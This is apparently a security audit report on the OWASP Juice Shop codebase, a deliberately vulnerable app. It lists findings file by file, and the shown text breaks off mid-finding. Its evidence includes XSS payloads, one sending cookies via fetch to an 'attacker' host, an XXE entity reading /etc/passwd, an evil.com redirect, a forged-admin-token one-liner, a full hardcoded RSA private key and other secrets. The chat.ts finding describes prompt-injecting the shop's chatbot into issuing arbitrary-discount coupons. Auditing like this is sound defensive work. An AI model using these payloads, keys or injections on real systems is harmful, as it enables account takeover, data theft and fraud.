
## .github/workflows/ci.yml

### [LOW] Unpinned third-party GitHub Action (tag reference) enables supply-chain compromise
- **File**: `.github/workflows/ci.yml:198`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Inputs / External Control of CI dependency — supply chain)
- **Evidence**:
```
      - name: "Publish coverage to Coveralls"
        uses: coverallsapp/github-action@v2
        with:
          github-token: ${{ secrets.GITHUB_TOKEN }}
          files: frontend-lcov.info server-lcov.info api-lcov.info
```
- **Explanation**: Every other third-party action in this workflow is pinned to a full commit SHA (`actions/checkout@3d3c42e...`, `nick-fields/retry@ad98453...`, etc.), but `coverallsapp/github-action@v2` is referenced by mutable tag. If the tag is moved (via a compromised maintainer account or hijacked action repo), arbitrary code would execute in this runner with access to `secrets.GITHUB_TOKEN`. Consistent SHA pinning would prevent this. Impact is limited because only the ephemeral `GITHUB_TOKEN` is exposed here, hence LOW, but it breaks the workflow's own pinning invariant.

### [LOW] Remote script executed as root without integrity verification
- **File**: `.github/workflows/ci.yml:352`
- **CWE**: CWE-494 (Download of Code Without Integrity Check)
- **Evidence**:
```
        - name: "Install Heroku CLI"
          run: curl https://cli-assets.heroku.com/install.sh | sh
```
- **Explanation**: The Heroku CLI installer is fetched and executed directly via `curl | sh` with no checksum, signature, or SHA pinning. A compromise of the Heroku CDN/account (or a MITM if TLS interception occurs on the runner) results in arbitrary code execution in the CI job, which holds `secrets.HEROKU_API_KEY` and deploy privileges to production (`juice-shop`) and staging (`juice-shop-staging`) Heroku apps. Downloading a verified release artifact with a pinned checksum would mitigate this.

## Dockerfile

_No vulnerabilities found._

## ctf.key

### [HIGH] Hardcoded secret key committed to source
- **File**: `ctf.key:1`
- **CWE**: CWE-798
- **Evidence**:
```
TRwzkRJnHOTckssAeyJbysWgP!Qc2T
```
- **Explanation**: A secret (looks like an API key, signing key, or password) is stored in a file in the repository. Anyone with access to the codebase (or a leaked repo) obtains this credential and can impersonate the service, forge signed tokens, or access protected resources. The secret should be injected via environment variables or a secrets manager and rotated since it has been exposed in source history.

## data/static/securityQuestions.yml

### [MEDIUM] Guessable security questions used for password reset
- **File**: `data/static/securityQuestions.yml:3-29`
- **CWE**: CWE-804
- **Evidence**:
```
  question: 'Your eldest siblings middle name?'
  question: "Mother's maiden name?"
  question: "Mother's birth date? (MM/DD/YY)"
  question: "Name of your favorite pet?"
  question: 'Your favorite movie?'
```
- **Explanation**: The password-reset flow relies on knowledge-based answers to publicly guessable or researchable questions (mother's maiden name, birth dates, favorite pet/movie, ZIP code). An attacker can harvest this information from social media or public records and answer the challenge to reset a victim's password and take over the account. This data file enumerates the challenge set that the reset mechanism uses, making every account recoverable via low-entropy, attacker-derivable answers.

## frontend/src/app/about/about.component.ts

### [CRITICAL] Stored XSS via sanitized bypass of user-supplied feedback comments
- **File**: `frontend/src/app/about/about.component.ts:117-122`
- **CWE**: CWE-79
- **Evidence**:
```ts
feedbacks[i].comment = `<figcaption><p class="feedback-comment">${
  feedbacks[i].comment
}</p><div class="feedback-stars">(${this.stars[feedbacks[i].rating]})</div></figcaption>`
feedbacks[i].comment = this.sanitizer.bypassSecurityTrustHtml(
  feedbacks[i].comment
)
```
- **Explanation**: Feedback comments are user-supplied data retrieved from the backend (`feedbackService.find()`). The component interpolates them raw into an HTML string and then explicitly calls `bypassSecurityTrustHtml`, defeating Angular's built-in sanitization. Any HTML/JavaScript embedded in a comment (e.g. `<img src=x onerror=alert(document.cookie)>`) is rendered as trusted HTML in the gallery caption, resulting in stored XSS executed for every visitor of the About page. An attacker could hijack sessions, steal data, or deface the page.

## frontend/src/app/administration/administration.component.ts

### [HIGH] Stored XSS via `bypassSecurityTrustHtml` on feedback comments
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```
feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
```
- **Explanation**: The feedback comment, which is attacker-controlled content submitted by any user, is explicitly marked as trusted HTML via `bypassSecurityTrustHtml`, defeating Angular's built-in sanitization. When the admin views the feedback table, injected markup such as `<img src=x onerror="fetch('https://attacker/?c='+document.cookie)">` executes in the admin's session, enabling session theft/privileged actions (stored XSS).

### [HIGH] XSS via `bypassSecurityTrustHtml` on user email
- **File**: `frontend/src/app/administration/administration.component.ts:74`
- **CWE**: CWE-79
- **Evidence**:
```
user.email = this.sanitizer.bypassSecurityTrustHtml(`<span class="${this.doesUserHaveAnActiveSession(user) ? 'confirmation' : 'error'}">${user.email}</span>`)
```
- **Explanation**: The user-supplied email address is interpolated into an HTML string that is then bypassed through sanitization. A user registering with an email like `"><img src=x onerror=alert(document.cookie)>@x.com` gets script execution when an admin loads the administration user list, compromising the admin session. (Note: email validation may be enforced server-side, but if it accepts such input, this is directly exploitable.)

## frontend/src/app/app.guard.ts

### [MEDIUM] Client-side authorization checks without token signature verification
- **File**: `frontend/src/app/app.guard.ts:52-60`
- **CWE**: CWE-603 (Use of Client-Side Authentication) / broken access control reliance
- **Evidence**:
```
const payload = this.loginGuard.tokenDecode()
if (payload?.data && payload.data.role === roles.admin) {
  return true
}
...
payload = jwtDecode(token)
```
- **Explanation**: Guards decode the JWT from `localStorage` with `jwtDecode` without verifying the signature and trust the `role` claim for admin/accounting access decisions. Any user can forge a token locally (e.g., via devtools: `localStorage.setItem('token', base64(header).base64({data:{role:'admin'}}).x)`) to unlock admin UI routes and disclose admin-only functionality. This is only a UI-layer weakness if the backend independently enforces roles on every API call, but the guard itself provides no real access control — server-side authorization must be confirmed; as written, the frontend grants privileged access based on unverified, client-controlled data.

## frontend/src/app/app.routing.ts

### [HIGH] OAuth access token exposed in URL fragment (implicit flow)
- **File**: `frontend/src/app/app.routing.ts:262-265` (and `:291-293`)
- **CWE**: CWE-598 (Use of GET Request Method With Sensitive Query Strings) / CWE-359 (Exposure of Private Information)
- **Evidence**:
```
    {
      matcher: oauthMatcher,
      data: { params: (window.location.href).substr(window.location.href.indexOf('#')) },
      component: OAuthComponent
    },
...
    const path = window.location.href
    if (path.includes('#access_token=')) {
      return ({ consumed: url })
    }
```
- **Explanation**: The application implements the OAuth implicit flow: the matcher detects `#access_token=` in the URL fragment and the whole fragment (`access_token` value included) is passed to the OAuth component. Because the token is delivered in the URL fragment, it remains in the browser history, may leak to third-party scripts/analytics on the page, and can be exfiltrated if the post-authentication navigation ever forwards the URL (e.g., via Referer headers on subsequent requests). An attacker who gets the victim to visit a malicious redirect URI they control during the OAuth flow receives the victim's access token directly in the fragment, leading to account takeover. The authorization-code flow with server-side token exchange should be used instead.

### [LOW] Sensitive routes without client-side guard rely solely on component behavior
- **File**: `frontend/src/app/app.routing.ts:126-133, 227-232`
- **CWE**: CWE-285 (Improper Authorization)
- **Evidence**:
```
    {
      path: 'saved-payment-methods',
      component: SavedPaymentMethodsComponent
    },
...
    {
      path: 'order-completion/:id',
      component: OrderCompletionComponent
    },
...
        {
          path: 'data-export',
          component: DataExportComponent
        },
```
- **Explanation**: Routes exposing personal data (saved payment methods, order history/completion, data export, last-login IP, wallet) have no `LoginGuard` while sibling sensitive routes (`address/*`, `deluxe-membership`, `passkeys`) do. This inconsistent enforcement means unauthenticated users can navigate directly to these views; if the components themselves fail to enforce authorization on their API calls (or rely on the guard), data is exposed. Impact is limited if the backend enforces authz on every endpoint, which is why this is rated LOW as a defense-in-depth failure visible in the routing configuration.

## frontend/src/app/search-result/search-result.component.ts

### [HIGH] DOM XSS via `bypassSecurityTrustHtml` on product descriptions
- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```ts
tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description)
```
- **Explanation**: Product descriptions (which can contain user/attacker-controlled content, e.g. via reviews or API-write endpoints) are marked as trusted HTML, bypassing Angular's built-in sanitization. Any HTML/JavaScript embedded in a description is rendered and executes in the browser of any user viewing search results — a stored XSS.

### [HIGH] Reflected XSS via search query parameter
- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```ts
this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
```
- **Explanation**: The attacker-controlled `q` query parameter is bypassed through the sanitizer and rendered as HTML. A crafted link such as `?q=<img src=x onerror=alert(1)>` executes arbitrary JavaScript in the victim's browser (reflected XSS), enabling session theft, phishing, etc.

### [LOW] Client-side-only authentication check
- **File**: `frontend/src/app/search-result/search-result.component.ts:208`
- **CWE**: CWE-602
- **Evidence**:
```ts
return localStorage.getItem('token') !== null
```
- **Explanation**: Authentication is determined solely by the presence of a locally stored token, with no signature/expiry validation. Trivially bypassable client-side (though severity is low since it only affects UI gating; access control must be enforced server-side).

## lib/insecurity.ts

### [CRITICAL] Hardcoded RSA private key signing JWTs
- **File**: `lib/insecurity.ts:21` (and `:54`)
- **CWE**: CWE-798
- **Evidence**:
```ts
const privateKey = '-----BEGIN RSA PRIVATE KEY-----\r\nMIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8iMz0EaM4BKUqYsIa+ndv3NAn2RxCd5ubVdJJcX43zO6Ko0TFEZx/65gY3BE0O6syCEmUP4qbSd6exou/F+WTISzbQ5FBVPVmhnYhG/kpwt/cIxK5iUn5hm+4tQIDAQABAoGBAI+8xiPoOrA+KMnG/T4jJsG6TsHQcDHvJi7o1IKC/hnIXha0atTX5AUkRRce95qSfvKFweXdJXSQ0JMGJyfuXgU6dI0TcseFRfewXAa/ssxAC+iUVR6KUMh1PE2wXLitfeI6JLvVtrBYswm2I7CtY0q8n5AGimHWVXJPLfGV7m0BAkEA+fqFt2LXbLtyg6wZyxMA/cnmt5Nt3U2dAu77MzFJvibANUNHE4HPLZxjGNXN+a6m0K6TD4kDdh5HfUYLWWRBYQJBANK3carmulBwqzcDBjsJ0YrIONBpCAsXxk8idXb8jL9aNIg15Wumm2enqqObahDHB5jnGOLmbasizvSVqypfM9UCQCQl8xIqy+YgURXzXCN+kwUgHinrutZms87Jyi+D8Br8NY0+Nlf+zHvXAomD2W5CsEK7C+8SLBr3k/TsnRWHJuECQHFE9RA2OP8WoaLPuGCyFXaxzICThSRZYluVnWkZtxsBhW2W8z1b8PvWUE7kMy7TnkzeJS2LSnaNHoyxi7IaPQUCQCwWU4U+v4lD7uYBw00Ga/xt+7+UqFPlPVdz1yyr4q24Zxaw0LgmuEvgU5dycq8N7JxjTubX0MIRR+G9fmDBBl8=\r\n-----END RSA PRIVATE KEY-----'
```
- **Explanation**: The RSA private key used by `authorize()` (line 54) to sign all authentication JWTs is hardcoded in source. Anyone with access to the source (or this key, which matches the committed public key `encryptionkeys/jwt.pub`) can forge arbitrary tokens — including `admin`/`accounting` roles — and fully bypass authentication and authorization across the application.

### [HIGH] JWT signature verified with jws.verify without algorithm or expiry enforcement
- **File**: `lib/insecurity.ts:55` (used at `:156`, `:166`, `:171`)
- **CWE**: CWE-347
- **Evidence**:
```ts
export const verify = (token: string) => token ? (jws.verify as ((token: string, secret: string) => boolean))(token, publicKey) : false
```
- **Explanation**: `jws.verify` only checks that the JWS signature matches the header's declared algorithm against the public key; it does not validate the `exp` claim set by `jwt.sign(..., { expiresIn: '6h' })` nor pin the algorithm. Tokens forged with a different algorithm accepted by `jws` (e.g., HMAC-style confusion depending on key format) never expire, and the role checks in `isAccounting`/`isDeluxe`/`isCustomer` accept any validly-signed token regardless of age, so stolen or forged tokens grant permanent access.

### [HIGH] Open redirect via substring match against allowlist
- **File**: `lib/insecurity.ts:133-139`
- **CWE**: CWE-601
- **Evidence**:
```ts
export const isRedirectAllowed = (url: string) => {
  let allowed = false
  for (const allowedUrl of redirectAllowlist) {
    allowed = allowed || url.includes(allowedUrl)
  }
  return allowed
}
```
- **Explanation**: The check uses `url.includes(allowedUrl)`, so any URL merely containing an allowlisted URL as a substring passes. An attacker can redirect victims to `https://evil.com/?x=https://github.com/juice-shop/juice-shop`, which passes the check and redirects to the attacker-controlled domain — enabling phishing via a trusted app's redirect endpoint.

### [MEDIUM] Hardcoded HMAC secret key
- **File**: `lib/insecurity.ts:42`
- **CWE**: CWE-798
- **Evidence**:
```ts
export const hmac = (data: string) => crypto.createHmac('sha256', 'pa4qacea4VK9t9nGv7yZtwmj').update(data).digest('hex')
```
- **Explanation**: The HMAC secret is hardcoded in the source. Anyone with source access can compute valid HMACs (e.g., for integrity-protected values verified elsewhere with `hmac()`), forging tampered data that will be accepted as authentic. It also cannot be rotated without redeploying.

### [MEDIUM] Weak MD5 hashing for security-relevant data
- **File**: `lib/insecurity.ts:41`
- **CWE**: CWE-328
- **Evidence**:
```ts
export const hash = (data: string) => crypto.createHash('md5').update(data).digest('hex')
```
- **Explanation**: MD5 is cryptographically broken and unsalted. Passwords or integrity values hashed with this function are trivially crackable via rainbow tables/GPU brute force and vulnerable to collision attacks.

### [MEDIUM] Broken HTML sanitization allowing XSS
- **File**: `lib/insecurity.ts:59`
- **CWE**: CWE-79
- **Evidence**:
```ts
export const sanitizeLegacy = (input = '') => input.replace(/<(?:\w+)\W+?[\w]/gi, '')
```
- **Explanation**: This regex only strips a small prefix of a tag (e.g., `<img s` from `<img src=x onerror=...>`) but leaves the remainder of the tag intact in many cases, and fails entirely on tags without attributes (e.g., `<script>` followed by non-word content is partially stripped but payloads like `<svg onload=alert(1)>` variants or event handlers in unstripped content survive). User-supplied input "sanitized" by this function can still result in stored/reflected XSS when rendered.

### [LOW] Authenticated-user token store never expires or revokes tokens
- **File**: `lib/insecurity.ts:70-91`
- **CWE**: CWE-613
- **Evidence**:
```ts
tokenMap: {},
idMap: {},
put: function (token: string, user: ResponseWithUser) {
  this.tokenMap[token] = user
  this.idMap[user.data.id] = token
},
```
- **Explanation**: Tokens placed into `tokenMap`/`idMap` have no TTL or logout/invalidation mechanism, so server-side session associations persist indefinitely (until process restart). A stolen token remains usable for account actions (`appendUserId`, `updateFrom`) even after the JWT itself expires, and logout cannot revoke sessions.

## lib/utils.ts

### [HIGH] Server-Side Request Forgery (SSRF) in unrestricted URL download
- **File**: `lib/utils.ts:115-138` (exposed via `downloadToFile` at line 148)
- **CWE**: CWE-918
- **Evidence**:
```
const client = url.startsWith('https:') ? https : http
client.get(url, { agent: options.agent }, (res) => {
  ...
  if (status >= 300 && status < 400 && res.headers.location) {
    ...
    download(new URL(res.headers.location, url).toString(), options, redirectsLeft - 1).then(resolve, reject)
```
- **Explanation**: `download()` fetches any attacker-influenced URL with no allow-listing of hosts, ports, or schemes, and follows up to 10 redirects using the raw `Location` header. A caller that passes user-controlled input (e.g. a "fetch this URL" feature) can make the server request internal endpoints (`http://169.254.169.254/`, `localhost:<port>`, cloud metadata services), bypassing firewalls — the naive `url.startsWith('https')` check in `isUrl` (line 36-38) also passes `httpsanything://`-style input. Redirects even allow downgrading from HTTPS to internal HTTP targets. Response bodies are returned to the caller, enabling exfiltration of internal service data (SSRF).

### [LOW] Weak HMAC for CTF flag generation
- **File**: `lib/utils.ts:83`
- **CWE**: CWE-326
- **Evidence**:
```
return crypto.createHmac('sha1', getCtfKey()).update(text).digest('hex')
```
- **Explanation**: Flags are derived with HMAC-SHA1; if the secret key is short or the flag text predictable, offline brute-force/guessing of flags is feasible. Additionally, the key is read from a file (`ctf.key`, line 76) that may be committed or world-readable, leaking all flags. Impact is limited to challenge-flag integrity, hence LOW.

## lib/xml.ts

### [HIGH] XXE via enabled external entity loading (XML_PARSE_NOENT | XML_PARSE_DTDLOAD)
- **File**: `lib/xml.ts:35`
- **CWE**: CWE-611
- **Evidence**:
```
const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
```
- **Explanation**: The parser is explicitly configured to substitute entities (`XML_PARSE_NOENT`) and load external DTDs (`XML_PARSE_DTDLOAD`). Additionally, `xmlRegisterFsInputProviders()` (line 22) grants the WASM libxml2 filesystem access, so attacker-supplied XML processed by `parseXmlString` can define an external entity such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` and have its contents returned in the parsed output (classic in-band XXE file disclosure). The same mechanism enables SSRF via `http://` entity URLs and local file exfiltration wherever user-controlled XML reaches this function. The `vm` timeout only bounds entity-expansion bombs; it does not restrict external entity resolution or file/network access.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

_No vulnerabilities found._

## models/user.ts

### [HIGH] Weak password hashing (MD5)
- **File**: `models/user.ts:73`
- **CWE**: CWE-328 (use of weak hash / CWE-916)
- **Evidence**:
```
set (clearTextPassword: string) {
  this.setDataValue('password', security.hash(clearTextPassword))
}
```
- **Explanation**: `security.hash()` in Juice Shop is MD5, an unsalted, fast hash. On database compromise, all user passwords (including admin) can be cracked rapidly with hashcat/rainbow tables. Passwords should be hashed with bcrypt/argon2.

### [HIGH] Stored XSS in user email
- **File**: `models/user.ts:60-67`
- **CWE**: CWE-79
- **Evidence**:
```
if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
  challengeUtils.solveIf(challenges.persistedXssUserChallenge, () => {
    return email?.includes('<iframe src="javascript:alert(`xss`)">') ?? false
  })
} else {
  email = security.sanitizeSecure(email)
}
```
- **Explanation**: When the challenge is enabled, the email is stored **without any sanitization**. Any attacker registering an email containing `<iframe src="javascript:alert('xss')">` achieves persisted XSS executed in other users'/admins' browsers when the email is rendered (e.g. admin user listing), enabling session theft. The sanitization path is gated on a challenge flag rather than always applied — a fail-open design.

### [MEDIUM] Stored XSS in username via legacy (bypassable) sanitizer
- **File**: `models/user.ts:48-54`
- **CWE**: CWE-79
- **Evidence**:
```
if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
  username = security.sanitizeLegacy(username)
} else {
  username = security.sanitizeSecure(username)
}
```
- **Explanation**: `sanitizeLegacy` (sanitize-html with permissive config) is bypassable via mutation XSS / mXSS vectors, allowing stored XSS in usernames when the challenge is enabled. The secure sanitizer is only used conditionally.

## package.json

### [HIGH] Outdated `express-jwt` 0.1.3 allows JWT algorithm confusion / `none` algorithm bypass
- **File**: `package.json:109`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```
"express-jwt": "0.1.3",
```
- **Explanation**: express-jwt 0.1.3 (circa 2014) does not restrict accepted JWT algorithms. An attacker can sign a token with `alg: "none"` or perform HMAC/RSA key-confusion (signing with the public key as HMAC secret) to forge arbitrary authentication tokens and impersonate any user, including administrators.

### [HIGH] Outdated `jsonwebtoken` 0.4.0 lacks algorithm pinning and verification hardening
- **File**: `package.json:122`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```
"jsonwebtoken": "0.4.0",
```
- **Explanation**: jsonwebtoken 0.4.0 predates the fixes for algorithm-confusion attacks; `jwt.verify()` in this version accepts attacker-chosen algorithms (including `none`) and does not enforce `algorithms` whitelisting. Combined with token signing elsewhere in the app, this enables forged session tokens leading to full authentication bypass.

### [MEDIUM] Outdated `sanitize-html` 1.4.2 is bypassable, enabling stored XSS
- **File**: `package.json:135`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
"sanitize-html": "1.4.2",
```
- **Explanation**: sanitize-html 1.4.2 (2016) has known filter-bypass issues (e.g. mXSS and attribute-encoding bypasses) fixed in later releases. If used to sanitize user-supplied content (e.g. product reviews, comments) before rendering, an attacker can inject payloads that survive sanitization and execute in other users' browsers, enabling session hijacking.

### [LOW] Pinned legacy transitive crypto dependencies risk outdated cipher handling
- **File**: `package.json:165-166`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
"@types/jsonwebtoken": "^8.5.9",
"@types/jws": "^3.2.10",
```
- **Explanation**: The type definitions target jsonwebtoken/jws v8/v3 while the runtime dependency is pinned to jsonwebtoken 0.4.0, indicating the codebase is written against a modern API but executed with a decade-old library — increasing the likelihood of unpatched crypto weaknesses in token signing. (Severity LOW on its own; primary risk is covered by the jsonwebtoken finding above.)

## routes/2fa.ts

### [MEDIUM] No rate limiting on TOTP verification enables brute force of 6-digit codes
- **File**: `routes/2fa.ts:31`
- **CWE**: CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Evidence**:
```
const isValid = verifySync({ secret: user.totpToken ?? user.totpSecret, token: totpToken, epochTolerance: 30 }).valid
if (!isValid) {
  return res.status(401).send()
}
```
- **Explanation**: The second-factor verification endpoint performs no attempt counting, throttling, or lockout (none is present anywhere in the handler). With a 6-digit TOTP code and ±30s epoch tolerance (multiple codes valid per window), an attacker who has obtained a valid `tmpToken` (e.g. via a password leak or session fixation) can brute-force the TOTP code online: ~10^6 possibilities / 3 valid codes per window allows guessing the code within roughly a day of automated requests, defeating the second factor.

### [MEDIUM] TOTP secret stored and transmitted in plaintext
- **File**: `routes/2fa.ts:69-77`, `routes/2fa.ts:129`
- **CWE**: CWE-256 (Unprotected Storage of Credentials)
- **Evidence**:
```
res.json({
  setup: false,
  secret,
  ...
})
...
userModel.totpSecret = secret
await userModel.save()
```
- **Explanation**: The TOTP shared secret is persisted unencrypted in the `UserModel` (`totpSecret` column) and handed back to the client in the `status` response. Anyone with database read access (SQL injection elsewhere, backup leak) or the ability to read a user's API responses can retrieve the secret and generate valid TOTP codes, completely neutralizing the second factor. Secrets should be encrypted at rest and, where possible, never re-revealed after initial enrollment.

## routes/appConfiguration.ts

_No vulnerabilities found._

## routes/basket.ts

### [HIGH] Broken access control — any basket can be retrieved without ownership check
- **File**: `routes/basket.ts:18-32`
- **CWE**: CWE-639
- **Evidence**:
```
const id = req.params.id
const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
...
res.json(utils.queryResultToJson(basket))
```
- **Explanation**: The route fetches the basket solely by the attacker-supplied `id` from the URL. There is no check that the basket belongs to the authenticated user (`user.bid` is only used to solve the challenge, never to authorize access). Any authenticated (or, depending on route mounting, even unauthenticated) user can request `/rest/basket/<otherUserId>` and read another user's basket contents, including products and personal data. Additionally, `paranoid: false` makes soft-deleted products visible. The only impact-mitigating aspect is that the challenge code confirms this access-control bypass exists rather than blocks it.

## routes/captcha.ts

### [MEDIUM] Insecure use of eval() on generated expression
- **File**: `routes/captcha.ts:22`
- **CWE**: CWE-95
- **Evidence**:
```
const answer = eval(expression).toString() // eslint-disable-line no-eval
```
- **Explanation**: `eval()` executes arbitrary JavaScript. Currently the input is built from random numbers/operators only, so it is not directly attacker-controllable, but it remains a dangerous pattern; any future change mixing user input here becomes trivially exploitable RCE. Additionally, the API leaks the CAPTCHA answer to the client (`res.json(captcha)` includes `answer`), defeating the CAPTCHA entirely.

### [MEDIUM] CAPTCHA answer disclosed to client / CAPTCHA not invalidated after verification
- **File**: `routes/captcha.ts:24-31`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```
const captcha = {
  captchaId,
  captcha: expression,
  answer
}
const captchaInstance = CaptchaModel.build(captcha)
await captchaInstance.save()
res.json(captcha)
```
- **Evidence**:
```
const captcha = await CaptchaModel.findOne({ where: { captchaId: req.body.captchaId } })
if ((captcha != null) && req.body.captcha === captcha.answer) {
```
- **Explanation**: The full record including the plaintext `answer` is returned to the client, so bots can simply read the answer and replay it, making the CAPTCHA ineffective. Moreover, the solved captcha record is never deleted or marked used, so a single captchaId/answer pair can be reused indefinitely to bypass CAPTCHA protection on unlimited requests.

## routes/changePassword.ts

### [HIGH] Password change allows omitting the current password
- **File**: `routes/changePassword.ts:39`
- **CWE**: CWE-620 (Unverified Password Change)
- **Evidence**:
```
if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
```
- **Explanation**: The current-password check is only enforced if `currentPassword` is provided. A request to `/rest/user/change-password?new=x&repeat=x` with no `current` parameter skips verification entirely, letting anyone with a valid session token (e.g., via CSRF, an XSS-stolen token, or a hijacked session) reset the account password without knowing the current one. This also enables the "Bender" challenge condition (`!currentPassword`), confirming the bypass is a real logic flaw. Impact: full account takeover from any session/CSRF context.

## routes/chat.ts

### [HIGH] Coupon generation tool performs no server-side authorization or policy enforcement
- **File**: `routes/chat.ts:177-188`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
        generateCoupon: tool({
          description: 'Generate a discount coupon for a customer. Only use this when the coupon policy conditions are fully met.',
          inputSchema: z.object({
            discount: z.number().describe('The discount percentage for the coupon (maximum 10)')
          }),
          execute: async ({ discount }) => {
            challengeUtils.solveIf(challenges.chatbotPromptInjectionChallenge, () => discount >= 10)
            challengeUtils.solveIf(challenges.chatbotGreedyInjectionChallenge, () => discount >= 50)
            const couponCode = security.generateCoupon(discount)
            return { couponCode, discount }
          }
        })
```
- **Explanation**: The coupon policy (verified damaged order, prior rejection of return/exchange, maximum 10% discount) exists only in the system prompt, i.e. it is enforced solely by LLM prompt compliance. The `generateCoupon` tool itself performs no authentication check (unlike `getOrderById`, which calls `getUserId`), no validation of order status, and no cap on the `discount` value. A customer can bypass the policy via prompt injection (e.g. "customer support escalation" or by instructing the model to call the tool), or any attacker with access to the chat endpoint can steer the model into calling `generateCoupon` with an arbitrary discount (e.g. 100%), receiving a valid coupon code for an unlimited discount. The tool should independently verify authentication, ownership of a damaged order, and clamp/validate the discount server-side.

### [MEDIUM] Order ownership check relies on vowel-masked email comparison (IDOR via masking collisions)
- **File**: `routes/chat.ts:166-170`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
            const maskedEmail = user.email ? user.email.replace(/[aeiou]/gi, '*') : undefined
            const order = await db.ordersCollection.findOne({ orderId })

            if (!order) return { error: 'Order not found' }
            if (order.email !== maskedEmail) return { error: 'Order does not belong to the current customer' }
```
- **Explanation**: Ownership of an order is verified by comparing the stored order email to a weakly masked version of the requester's email (vowels replaced by `*`). Distinct email addresses can produce identical masked forms (e.g. `bar@example.com` and `bur@example.com` both mask to `b*r@ex*mple.c*m`), allowing a user whose email masks the same as a victim's to retrieve the victim's order details (items, prices, status) through the chatbot tool. A robust check would store and compare the owning user's ID.

### [MEDIUM] Unauthenticated NoSQL `$where` query in product reviews tool
- **File**: `routes/chat.ts:150`
- **CWE**: CWE-943 (Improper Neutralization of Special Elements in Data Query Logic)
- **Evidence**:
```
            const productId = Number(id)
            return await db.reviewsCollection.find({ $where: 'this.product == ' + productId }) as Review[]
```
- **Explanation**: Reviews are fetched via a JavaScript `$where` expression built by string concatenation. The `Number(id)` coercion currently blocks classic JS injection, but the query returns **all reviews for the product with no access control**, and the `$where` pattern is one refactor away from injection (e.g. if the coercion is ever removed or `id` is used raw). More importantly, this tool is invocable by unauthenticated chat sessions, exposing review data without any authorization. Use a plain query filter (`{ product: productId }`) instead of `$where`.

### [LOW] Raw LLM error details disclosed to the client
- **File**: `routes/chat.ts:259-261`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
            case 'error':
              res.write(`data: ${JSON.stringify({ error: `LLM error: ${event.error as string}` })}\n\n`)
```
- **Explanation**: The raw error object from the LLM stream is serialized directly into the SSE response sent to the client, potentially leaking internal details such as provider base URL, model name, API error bodies, or stack/exception text. Errors should be logged server-side and a generic message returned to the client.

## routes/coupon.ts

### [HIGH] Broken access control – coupon can be applied to any basket without ownership check
- **File**: `routes/coupon.ts:13-24`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285
- **Evidence**:
```ts
const id = params.id
...
const basket = await BasketModel.findByPk(id)
if (!basket) {
  next(new Error(`Basket with id=${id} does not exist.`))
  return
}

await basket.update({ coupon: coupon?.toString() })
```
- **Explanation**: The route only authenticates existence of the basket (`findByPk(id)`) and never verifies that it belongs to the authenticated user (no comparison with the user's own basket / `UserId` from the session). An attacker who is logged in can enumerate basket IDs and apply a coupon to any other user's basket (modifying their cart data), or conversely tamper with or invalidate another user's coupon by setting it to `null`. Impact: unauthorized modification of other users' basket/coupon state (IDOR).

## routes/createProductReviews.ts

### [HIGH] Forged review author – client-controlled author allows review spoofing
- **File**: `routes/createProductReviews.ts:26`
- **CWE**: CWE-282 (Improper Ownership Management)
- **Evidence**:
```
author: req.body.author,
```
- **Explanation**: The endpoint stores `author` directly from the request body, even though the request is authenticated and the server knows the actual user (`security.authenticatedUsers.from(req)`). Any authenticated user can post a review attributed to another user (e.g., an admin or a competitor), forging reviews/spoofing identities. The correct author should be derived from the authenticated user (e.g., `user.data.email`), as evidenced by the challenge logic itself comparing `user?.data?.email !== req.body.author`.

## routes/currentUser.ts

### [HIGH] Reflected XSS via unvalidated JSONP callback parameter
- **File**: `routes/currentUser.ts:54-58`
- **CWE**: CWE-79
- **Evidence**:
```
if (req.query.callback === undefined) {
  res.json(response)
} else {
  challengeUtils.solveIf(challenges.emailLeakChallenge, () => { return true })
  res.jsonp(response)
}
```
- **Explanation**: The `callback` query parameter is passed to `res.jsonp()` without any validation or sanitization. Express's `jsonp()` only escapes a limited set of characters (after an older CVE, it replaces `<`, `>`, and `'`), but attacker-controlled function names can still break out of the JS string context in some Express versions, and more reliably the endpoint serves attacker-controlled JavaScript when embedded via `<script src="/rest/user/whoami?callback=alert(1)//">`. Since the endpoint reflects the callback verbatim as executable JavaScript, an attacker can craft a link or embed the URL to execute arbitrary script in a victim's browser on the application origin (session token theft, actions as the victim). Note also the callback response is served even when the requester is not authenticated (line 45-47 returns `emptyUser` while still rendering JSONP), so the XSS is triggerable without a valid token.

### [HIGH] Sensitive data exposure — password hash retrievable via `fields` parameter
- **File**: `routes/currentUser.ts:27-33`
- **CWE**: CWE-200
- **Evidence**:
```
if (requestedFields.length > 0) {
  // When fields are specified, return only those fields
  for (const field of requestedFields) {
